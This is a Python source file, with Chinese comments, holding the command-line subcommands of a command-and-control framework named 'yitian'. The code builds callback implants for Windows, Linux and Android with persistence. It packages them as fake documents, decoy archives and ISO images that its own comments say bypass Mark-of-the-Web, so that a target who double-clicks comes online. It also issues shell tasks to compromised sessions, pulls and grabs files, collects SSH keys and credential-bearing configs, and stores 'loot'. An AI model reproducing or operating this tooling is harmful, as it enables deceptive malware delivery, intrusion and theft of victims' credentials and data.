# -*- coding: utf-8 -*-
"""CLI 子命令实现（自 cli.py 拆出，1.0.7；cli.py 在底部导入并保持命令入口不变）。"""
from .cli_common import *  # noqa: F401,F403
from .cli_common import _mask_secret  # noqa: F401


def cmd_gen(args):
    cfg = Config().load()
    srv = TeamServer(cfg)
    # --host 不填时用配置里的默认回连域名，与网页端保持一致。
    host = (args.host or "").strip() or (cfg.get("default_payload_host") or "").strip()
    if not host:
        raise SystemExit("[!] 没给 --host，配置里也没有 default_payload_host")
    # 端口同理：不填就取服务器实际监听的 tcp_port。
    #
    # 这里原先硬编码 8443，服务器换成 18443 之后没跟着改，结果是
    # 「不带 --port 构建出来的载荷全部连 8443」—— 一个没人监听的端口。
    # 现象是载荷双击后进程正常活着、AutoOps 日志一行不缺，就是不上线，
    # 从进程侧完全看不出问题。控制台和 API 一直传显式端口，所以只有
    # 命令行构建这一条路中招，藏得很深。
    port = args.port
    if not port:
        port = int(cfg.get("tcp_port") or 8443)
    spec = {
        "name": args.name or ("yj_" + base64.b32encode(os.urandom(4)).decode().lower().rstrip("=")),
        "host": host,
        "port": port,
        "transport": args.transport,
        "mode": args.mode,
        "sleep": args.sleep,
        "jitter": args.jitter,
    }
    if args.dns_domain:
        spec["dns_domain"] = args.dns_domain
    if args.relay_port: spec["relay_port"] = args.relay_port
    from .cli_extra import apply_gen_extra; apply_gen_extra(spec, args)
    if args.resolver:
        spec["resolver"] = args.resolver
        spec["resolver_port"] = args.resolver_port
    if getattr(args, "autopersist", False):
        spec["autopersist"] = True
    if getattr(args, "autohide", False):
        spec["autohide"] = True
    if getattr(args, "persist_method", None):
        spec["persist_method"] = args.persist_method
    if getattr(args, "debug", False):
        spec["debug"] = True
    if getattr(args, "lang", "cs") == "linux":
        # Linux 轨：单 .py，内嵌 lzma zipapp + 自落盘 stub，
        # 支持 `curl -fsSL <url> | python3 -` 直接管道执行。
        from .linux_builder import build_linux
        res = build_linux(srv, spec)
    else:
        # C# 原生轨：产物 40~50KB，目标机只需 .NET Framework（Win7 起预装）
        from .cs_builder import build_cs
        spec["icon"] = getattr(args, "icon", None) or ""
        spec["console"] = bool(getattr(args, "console", False))
        res = build_cs(srv, spec)
    print("[+] 已生成: %s" % res["path"])
    print("    大小: %d 字节 (%.2f MB)" % (res["size"], res["size"] / 1048576.0))
    print("    sha256: %s" % res["sha256"])
    print("    build_id: %s" % res["build_id"])
    print("    传输/模式: %s / %s" % (res["transport"], res["mode"]))
    if res.get("lang") == "cs":
        print("    形态: C# 原生 exe（%d KB，目标机无需 Python，仅需 .NET Framework 4.0+）"
              % (res["size"] // 1024))
        print("    编译器: %s" % res.get("compiler", "csc.exe"))
    elif res.get("lang") == "linux":
        print("    形态: Linux 单 .py（%d KB，curl -fsSL <url> | python3 - 可跑）"
              % (res["size"] // 1024))
    elif res.get("lang") == "java":
        print("    形态: Android APK（%d KB，minSdk 21 / Android 5.0+）"
              % (res["size"] // 1024))
        print("    包名: %s   桌面名: %s" % (res.get("pkg"), res.get("label")))
    if args.relay_port:
        print("    中继端口: %d（该植入体可作为父节点）" % args.relay_port)
    srv.store.close()


# ---------------------------------------------------------------------- bait --
def cmd_bait(args):
    """一条命令产出成品投递包：文档图标 + 隐藏 exe + 同名快捷方式。"""
    from . import bait as bait_mod

    cfg = Config().load()
    srv = TeamServer(cfg)

    kind = (args.kind or "pdf").lower()
    if kind not in bait_mod.KINDS:
        raise SystemExit("[!] 不支持的类型 %s，可选: %s"
                         % (kind, ", ".join(sorted(bait_mod.KINDS))))

    out_dir = os.path.abspath(args.out or os.getcwd())
    os.makedirs(out_dir, exist_ok=True)

    # 1) 先画图标，再拿它去编 exe，exe 自身也带文档图标。
    #    万一被翻到缓存目录，看着也像一份文档而不是可执行文件。
    tag = base64.b32encode(os.urandom(5)).decode().lower().rstrip("=")[:8]
    exe_icon = os.path.join(out_dir, "_icon_%s.ico" % tag)
    bait_mod.write_ico(kind, exe_icon)

    name = args.name or ("yj_" + base64.b32encode(os.urandom(4)).decode().lower().rstrip("="))
    host = (args.host or "").strip() or (cfg.get("default_payload_host") or "").strip()
    if not host:
        raise SystemExit("[!] 没给 --host，配置里也没有 default_payload_host")
    # 不填端口就跟随服务器实际监听的 tcp_port，理由见 cmd_gen
    port = args.port or int(cfg.get("tcp_port") or 8443)
    spec = {
        "name": name,
        "host": host,
        "port": port,
        "transport": args.transport,
        "mode": args.mode,
        "sleep": args.sleep,
        "jitter": args.jitter,
        "icon": exe_icon,
        "console": False,
        "autopersist": not args.no_persist,
        "autohide": False,
    }
    if args.dns_domain:
        spec["dns_domain"] = args.dns_domain
    if args.relay_port:
        spec["relay_port"] = args.relay_port

    from .cs_builder import build_cs
    print("[*] 正在编译 C# 载荷（约 3-8 秒）…")
    res = build_cs(srv, spec)
    srv.store.close()
    try:
        os.remove(exe_icon)
    except Exception:
        pass

    print("[+] 载荷已生成: %s (%.1f KB)" % (res["path"], res["size"] / 1024.0))

    # 2) 打包成可移植投递形态（lnk 用相对路径，整包可发走）
    pkg = bait_mod.make_bait(
        res["path"], out_dir, kind=kind, name=args.name_display,
        cache_dir=args.cache_dir)

    print("[+] 投递包已生成: %s" % pkg["root"])
    print("    给人看的文件 : %s" % os.path.basename(pkg["lnk"]))
    print("    显示为       : %s（%s 图标）" % (pkg["display"], kind.upper()))
    print("    实际执行     : %s\\%s" % (pkg["cache_name"], pkg["exe_name"]))
    print("    图标         : %s" % os.path.basename(pkg["icon"]))
    print("    上线地址     : %s:%d/%s  模式 %s" % (args.host, args.port,
                                                    args.transport, args.mode))
    print("    自动持久化   : %s" % ("否" if args.no_persist else "是"))
    print("")
    print("    整个目录打包发给对方，解压后双击 %s 即上线。" % pkg["display"])
    print("    路径全用相对引用，解压到任何位置都能用。")
    return 0


# ------------------------------------------------------------------- deliver --
def delivery_kinds():
    """延迟导入：让 --help 不因为 delivery 里的重依赖而变慢。"""
    from .delivery import KINDS
    return list(KINDS)


def cmd_deliver(args):
    """生成特殊投递形态（19 种，见 delivery.KINDS）。

    与 bait 的分工：bait 是「文档图标 + 相对路径 lnk」这一种最通用的形态；
    deliver 提供 19 种可换的「打开就执行」外壳，按目标的防护水平挑选。
    可以给 --exe 用现成载荷，也可以 --host 现场编一个。

    新增的 --bait 参数：给 iso/img/zip 塞一份真实诱饵文档（合同/发票/图片），
    目标解压后先看到真文件，会认为整包都是正常资料。
    """
    from . import delivery

    kind = (args.kind or "hta").lower()
    if kind not in delivery.KINDS:
        raise SystemExit("[!] 不支持的形态 %s，可选: %s"
                         % (kind, ", ".join(sorted(delivery.KINDS))))

    out_dir = os.path.abspath(args.out or os.getcwd())
    os.makedirs(out_dir, exist_ok=True)

    # 1) 拿到载荷 exe
    exe_path = args.exe
    if not exe_path:
        if not args.host:
            raise SystemExit("[!] 要么给 --exe <现成载荷>，要么给 --host 现场编译")
        cfg = Config().load()
        srv = TeamServer(cfg)
        name = args.name or ("yj_" + base64.b32encode(os.urandom(4)).decode().lower().rstrip("="))
        spec = {
            "name": name,
            "host": args.host,
            # 不填端口就跟随服务器实际监听的 tcp_port，理由见 cmd_gen
            "port": args.port or int(cfg.get("tcp_port") or 8443),
            "transport": args.transport,
            "mode": args.mode,
            "sleep": args.sleep,
            "jitter": args.jitter,
        }
        if args.dns_domain:
            spec["dns_domain"] = args.dns_domain
        if args.lang == "linux":
            from .linux_builder import build_linux
            print("[*] 正在打包 Linux 单文件载荷…")
            res = build_linux(srv, spec)
        else:
            from .cs_builder import build_cs
            spec["icon"] = ""
            spec["console"] = False
            print("[*] 正在用 csc.exe 编译 C# 载荷（约 3-8 秒）…")
            res = build_cs(srv, spec)
        srv.store.close()
        exe_path = res["path"]
        print("[+] 载荷: %s (%d 字节)" % (exe_path, res["size"]))

    # 2) 包成目标形态
    kw = {}
    if kind in ("iso", "img", "zip"):
        kw["vol"] = args.vol or "DATA"
        kw["decoy"] = args.decoy or "资料"
        kw["with_icon"] = True
        kw["kind_icon"] = args.icon_kind or "folder"
        if getattr(args, "bait", None):
            bp = os.path.abspath(args.bait)
            if os.path.isfile(bp):
                kw["bait"] = bp
            else:
                print("[!] 诱饵文件不存在，已忽略: %s" % bp)
    elif kind in ("url", "reg"):
        if args.unc:
            kw["unc"] = args.unc
    elif kind == "docm":
        if args.cmd:
            kw["cmd"] = args.cmd
    elif kind in ("hta", "htm"):
        kw["title"] = args.title or (args.name_display or "文档")

    r = delivery.deliver(exe_path, out_dir, kind=kind,
                         name=args.name_display, **kw)

    print("[+] 投递文件: %s" % r["artifact"])
    print("    形态     : %s — %s" % (kind, delivery.KINDS[kind]))
    print("    显示名   : %s" % r["display"])
    print("    文件大小 : %d 字节" % r["size"])
    print("    载荷大小 : %d 字节" % r["payload_size"])
    print("    触发方式 : %s" % r["trigger"])
    if r.get("companions"):
        print("    还需同目录: %s"
              % "、".join(c["name"] for c in r["companions"]))
    if kind in ("iso", "img"):
        print("    卷标     : %s" % kw["vol"])
        print("    Win10/11 双击即挂载成只读盘符，不经过 Mark-of-the-Web。")
    elif kind == "zip":
        print("    解压后根目录是 lnk，真身在隐藏子目录，全平台通用。")
    elif kind in ("hta", "vbs", "vbe", "wsf", "js", "jse", "htm", "bat", "ps1"):
        print("    载荷以 base64 内嵌，运行时落 %%TEMP%% 后拉起。")
    elif kind == "scr":
        print("    本质是 exe，双击走屏保关联直接执行（系统会带 /S 参数）。")
    elif kind == "lnk":
        print("    .lnk 只有几百字节，必须和载荷放同一目录一起发。")
    elif kind == "reg":
        print("    导入只写启动项，下次登录才跑；首次落地请配合其它形态。")
    return 0


# -------------------------------------------------------------------- packs --
def cmd_packs(args):
    """列出可下发的运行时能力包。"""
    from . import plugins
    rows = plugins.listing()
    print("%-10s %-46s %-8s %s" % ("NAME", "描述", "体积", "注入的命令"))
    print("-" * 110)
    for name, desc, cmds, size in rows:
        print("%-10s %-46s %-8s %s" % (name, desc, size, ",".join(cmds)))
    print("-" * 110)
    print("用法: python -m yitian.server.cli extend <session> <pack>")


# ------------------------------------------------------------------- extend --
def cmd_extend(args):
    """把能力包下发到在线会话，运行时注入新命令。"""
    from . import plugins
    cfg = Config().load()
    cli = ApiClient(cfg)
    got = plugins.packed(args.pack)
    if not got:
        raise SystemExit("[!] 未知能力包 %s，可选: %s"
                         % (args.pack, ", ".join(plugins.names())))
    pname, comp, raw = got
    r = cli.call("/api/extend", "POST",
                 {"session": args.session, "pack": pname})
    tid = r.get("task_id")
    print("[+] 已下发能力包 %s -> 会话 %s（任务 #%s）"
          % (pname, args.session, tid))
    print("    源码 %d 字节 -> 压缩 %d 字节（%.0f%%）"
          % (raw, len(comp), 100.0 * len(comp) / raw))
    print("    注入命令: %s" % ", ".join(plugins.get(pname)["cmds"]))
    if args.wait:
        for _ in range(30):
            time.sleep(1)
            t = cli.call("/api/task/%d" % tid)
            if t.get("status") in (2, 3):
                print("    结果: %s" % (t.get("output") or "").strip())
                return 0
        print("    (超时未返回，可用 result %s 查看)" % tid)
    return 0


# ------------------------------------------------------------------- sessions --
def cmd_sessions(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    data = cli.call("/api/sessions")
    rows = data.get("sessions") or []
    if not rows:
        print("(无会话)")
        return
    print("%-18s %-20s %-14s %-10s %-9s %-6s %-8s" %
          ("SESSION", "HOST", "USER", "OS", "TRANSPORT", "ALIVE", "LAST_SEEN"))
    now = time.time()
    for r in rows:
        ago = now - (r.get("last_seen") or 0) / 1000.0
        print("%-18s %-20s %-14s %-10s %-9s %-6s %6.0fs" % (
            r["id"], (r.get("hostname") or "")[:20], (r.get("username") or "")[:14],
            (r.get("os") or "")[:10], r.get("transport", ""),
            "yes" if r.get("alive") else "no", ago))


# ----------------------------------------------------------------------- task --
def cmd_task(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    if args.cmd in ("shell", "cmd"):
        arg = {"cmd": " ".join(args.rest)}
        cmd = "shell"
    else:
        arg = {}
        for kv in args.rest:
            if "=" in kv:
                k, v = kv.split("=", 1)
                arg[k] = v
        cmd = args.cmd
    res = cli.call("/api/task", "POST",
                   {"session": args.session, "cmd": cmd, "args": arg})
    # 200 响应里也可能没有 task_id（服务端走了「会话不在线就回提示」之类的
    # 分支）。裸 res["task_id"] 会抛 KeyError，操作员看到的是
    # `KeyError: 'task_id'` 加一屏 traceback，完全不知道该干什么。
    if not isinstance(res, dict) or "task_id" not in res:
        msg = (res or {}).get("error") if isinstance(res, dict) else res
        raise SystemExit("[!] 任务下发失败: %s" % (msg or res))
    tid = res["task_id"]
    print("[+] 任务已下发: id=%d" % tid)
    if args.wait:
        return _wait_task(cli, tid)


def _wait_task(cli, tid, timeout=120):
    end = time.time() + timeout
    while time.time() < end:
        t = cli.call("/api/task/%d" % tid)
        if t.get("status") in (2, 3):
            out = t.get("output") or ""
            sys.stdout.write(out)
            if out and not out.endswith("\n"):
                sys.stdout.write("\n")
            return 0 if t.get("status") == 2 else 1
        time.sleep(0.5)
    print("[!] 超时未返回")
    return 1


def cmd_result(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    t = cli.call("/api/task/%d" % args.task_id)
    sys.stdout.write(t.get("output") or "")
    return 0


# ------------------------------------------------------------------ 文件传输 --
class ApiBridge(object):
    """把 CLI 侧的下发/取回操作桥到已运行的 serve 进程。

    为什么需要这一层
        早期 CLI 直接 new 一个 TeamServer 然后调 srv.task()。这在
        「serve 没在跑」时是自洽的，但实际使用中 serve 一定在跑：
        CLI 新开的 TeamServer 有独立的 registry（空），找不到任何会话；
        更糟的是两个进程各自持有 SQLite 句柄，写入会互相锁。

        所以 CLI 的所有下发必须走 REST API，任务进的是 serve 进程的
        内存队列，植入体才能真正取到。这里实现一个 TeamServer 的鸭子
        替身，只暴露 transfer.py 用到的三个成员：
            task(sid, cmd, args) -> task_id
            store.get_task(tid)  -> dict（含 status / output）
            cfg.loot_dir
    """

    class _Store(object):
        def __init__(self, api):
            self._api = api

        def get_task(self, tid):
            # 必须带 b64=1：任务输出可能是 zip / exe 之类的二进制，
            # API 默认按文本解码会把非法字节换成 U+FFFD，导致文件损坏。
            try:
                t = self._api.call("/api/task/%d?b64=1" % int(tid))
            except SystemExit:
                return None
            except Exception:
                return None
            if not isinstance(t, dict) or "error" in t:
                return None
            if t.get("output_b64"):
                try:
                    t["output"] = base64.b64decode(t.get("output") or "")
                except Exception:
                    t["output"] = b""
            return t

    def __init__(self, cfg):
        self.cfg = cfg
        self.api = ApiClient(cfg)
        self.store = ApiBridge._Store(self.api)

    def task(self, session_id, cmd, args=None):
        r = self.api.call("/api/task", "POST",
                          {"session": session_id, "cmd": cmd, "args": args or {}})
        tid = r.get("task_id")
        if not tid:
            raise SystemExit("[!] 下发失败: %s" % r)
        return int(tid)

    def has_session(self, session_id):
        try:
            r = self.api.call("/api/sessions")
        except SystemExit:
            return False
        for s in (r.get("sessions") or []):
            if s.get("id") == session_id:
                return True
        return False

    def alive(self, session_id):
        try:
            r = self.api.call("/api/sessions/%s" % session_id)
        except SystemExit:
            return False
        return bool(r.get("alive"))


def _mk_server():
    """返回一个连到运行中 serve 的桥接对象。

    语义与 TeamServer 兼容（.task / .store.get_task / .cfg.loot_dir），
    但所有下发都通过 REST API 走 serve 进程的内存队列。
    """
    cfg = Config().load()
    return cfg, ApiBridge(cfg)


def _require_session(srv, sid):
    """提前校验会话，给出比「超时未返回」有用得多的报错。"""
    if not srv.has_session(sid):
        raise SystemExit("[!] 会话不存在: %s\n    先运行 `sessions` 看在线列表"
                         % sid)
    if not srv.alive(sid):
        print("[!] 警告：会话 %s 已掉线，任务可能不会被执行" % sid)


def cmd_pull(args):
    cfg, srv = _mk_server()
    try:
        _require_session(srv, args.session)
        from .transfer import fetch_remote
        r = fetch_remote(srv, args.session, args.path,
                         name=args.name or None, timeout=args.timeout)
        print("[+] 已保存: %s" % r["saved"])
        print("    大小: %d 字节  sha256: %s" % (r["size"], r["sha256"][:32]))
        return 0
    except Exception as exc:
        print("[!] %s" % exc)
        return 1


def cmd_push(args):
    cfg, srv = _mk_server()
    try:
        _require_session(srv, args.session)
        from .transfer import push_local
        r = push_local(srv, args.session, args.local, args.remote, timeout=args.timeout)
        print("[+] 已推送 %d 字节 -> %s" % (r["size"], r["remote"]))
        if r.get("result"):
            print("    目标机回应: %s" % r["result"])
        return 0
    except Exception as exc:
        print("[!] %s" % exc)
        return 1


def cmd_grab(args):
    cfg, srv = _mk_server()
    try:
        _require_session(srv, args.session)
        from .transfer import grab_and_pull
        r = grab_and_pull(srv, args.session, args.patterns, root=args.root,
                          max_mb=args.max_mb, timeout=args.timeout)
        print("[+] 打包 %s 个文件 -> %s" % (r.get("count"), r["saved"]))
        print("    压缩后 %d 字节" % r["size"])
        if r.get("extracted_to"):
            print("    已解压到: %s" % r["extracted_to"])
        if r.get("extract_error"):
            print("    (解压失败: %s)" % r["extract_error"])
        return 0
    except Exception as exc:
        print("[!] %s" % exc)
        return 1


# ------------------------------------------------------------------ 情报收集 --
def cmd_collect(args):
    cfg, srv = _mk_server()
    try:
        _require_session(srv, args.session)
        from .transfer import collect_report
        r = collect_report(srv, args.session, scope=args.scope,
                           timeout=args.timeout, save=not args.no_save)
        rep = r.get("report")
        if rep:
            b = rep.get("basic") or {}
            print("[+] %s  %s\\%s  %s" % (b.get("hostname", "?"),
                                          b.get("domain", ""), b.get("username", ""),
                                          b.get("os", "")))
            if b.get("ips"):
                print("    IP: %s" % ", ".join(b["ips"]))
            if "software" in rep:
                print("    软件 %d 个 / 自启动 %d 项 / 服务 %d 个 / USB 历史 %d 条"
                      % (len(rep.get("software") or []), len(rep.get("autostart") or []),
                         len(rep.get("services") or []), len(rep.get("usb_history") or [])))
            if "creds" in rep:
                c = rep["creds"]
                print("    SSH 密钥 %d 个 / 配置文件命中 %d 个"
                      % (len(c.get("ssh_keys") or []), len(c.get("configs") or [])))
            if r.get("saved"):
                print("    完整报告: %s" % r["saved"])
        else:
            print("[!] 报告无法解析为 JSON，原始长度 %d" % r.get("raw_len", 0))
            print("    (若提示未知命令，先: extend %s collect)" % args.session)
        return 0 if rep else 1
    except Exception as exc:
        print("[!] %s" % exc)
        return 1


def cmd_loot(args):
    cfg, srv = _mk_server()
    try:
        from .transfer import list_loot, loot_path
        if args.download:
            src = loot_path(srv, args.download)
            dst = os.path.join(os.getcwd(), os.path.basename(src))
            if os.path.exists(dst):
                stem, ext = os.path.splitext(dst)
                i = 1
                while os.path.exists("%s_%d%s" % (stem, i, ext)):
                    i += 1
                dst = "%s_%d%s" % (stem, i, ext)
            shutil.copy2(src, dst)
            print("[+] 已导出: %s" % dst)
            return 0
        rows = list_loot(srv)
        if not rows:
            print("(loot 为空)")
            return 0
        print("%-52s %12s  %s" % ("NAME", "SIZE", "MTIME"))
        for r in rows:
            print("%-52s %12s  %s" % (r["name"][:52], _human(r["size"]),
                                      time.strftime("%m-%d %H:%M",
                                                    time.localtime(r["mtime"]))))
        return 0
    except Exception as exc:
        print("[!] %s" % exc)
        return 1


def _human(n):
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return ("%d %s" % (n, unit)) if unit == "B" else ("%.1f %s" % (n, unit))
        n /= 1024.0
    return "%d B" % n


# ---------------------------------------------------------------------- watch --
def cmd_watch(args):
    cfg = Config().load()
    cli = ApiClient(cfg)
    print("[*] 事件流（Ctrl+C 退出）")
    since = 0
    try:
        while True:
            ev = cli.call("/api/events?since=%d" % since).get("events") or []
            for e in ev:
                since = max(since, e["id"])
                print("[%s] %s %s" % (e.get("level", "?"),
                                      (e.get("session_id") or "")[:8],
                                      e.get("message", "")))
            time.sleep(1.0)
    except KeyboardInterrupt:
        pass
    return 0


# -------------------------------------------------------------------- console --
def cmd_console(args):
    cfg = Config().load()
    url = "http://%s:%d/console" % (
        "127.0.0.1" if cfg.api_host in ("0.0.0.0", "") else cfg.api_host, cfg.api_port)
    print("[*] 控制台: %s" % url)
    print("[*] Token : %s" % (os.environ.get("YITIAN_API_TOKEN") or cfg.api_token))
    try:
        import webbrowser
        webbrowser.open(url)
    except Exception:
        pass
    return 0
